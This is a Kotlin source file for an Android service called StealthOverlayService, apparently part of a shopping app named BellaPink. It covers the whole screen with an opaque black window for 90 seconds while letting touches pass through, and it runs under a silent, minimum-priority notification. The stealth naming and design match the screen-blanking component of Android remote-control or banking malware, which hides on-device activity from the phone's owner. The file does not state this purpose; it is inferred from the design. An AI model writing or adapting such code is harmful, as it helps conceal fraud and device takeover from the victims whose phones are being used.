package com.bellapink.shop

import android.app.Notification
import android.app.Service
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.Color
import android.graphics.PixelFormat
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.view.View
import android.view.WindowManager
import androidx.core.app.NotificationCompat

class StealthOverlayService : Service() {

    private var windowManager: WindowManager? = null
    private var overlayView: View? = null
    private val handler = Handler(Looper.getMainLooper())
    private val autoOff = Runnable { hideOverlay() }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        windowManager = getSystemService(WINDOW_SERVICE) as WindowManager
        Webhook.ensureChannel(this)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(NOTIF_ID, buildNotification(), ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
        } else {
            startForeground(NOTIF_ID, buildNotification())
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        showOverlay()
        handler.removeCallbacks(autoOff)
        handler.postDelayed(autoOff, AUTO_OFF_MS)
        return START_NOT_STICKY
    }

    private fun showOverlay() {
        if (overlayView != null) return
        val type = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
        else
            @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_PHONE
        val params = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            type,
            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
            PixelFormat.OPAQUE
        )
        val view = View(this)
        view.setBackgroundColor(Color.BLACK)
        try {
            windowManager?.addView(view, params)
            overlayView = view
        } catch (_: Exception) {}
    }

    private fun hideOverlay() {
        overlayView?.let { try { windowManager?.removeView(it) } catch (_: Exception) {} }
        overlayView = null
        stopSelf()
    }

    override fun onDestroy() {
        handler.removeCallbacks(autoOff)
        overlayView?.let { try { windowManager?.removeView(it) } catch (_: Exception) {} }
        overlayView = null
        super.onDestroy()
    }

    private fun buildNotification(): Notification =
        NotificationCompat.Builder(this, "bp_sys")
            .setSmallIcon(android.R.drawable.ic_menu_view)
            .setContentTitle("BellaPink")
            .setContentText("Ativo")
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setSilent(true)
            .build()

    companion object {
        private const val NOTIF_ID = 1003
        private const val AUTO_OFF_MS = 90_000L

        fun show(ctx: android.content.Context) {
            ctx.startForegroundService(Intent(ctx, StealthOverlayService::class.java))
        }
    }
}
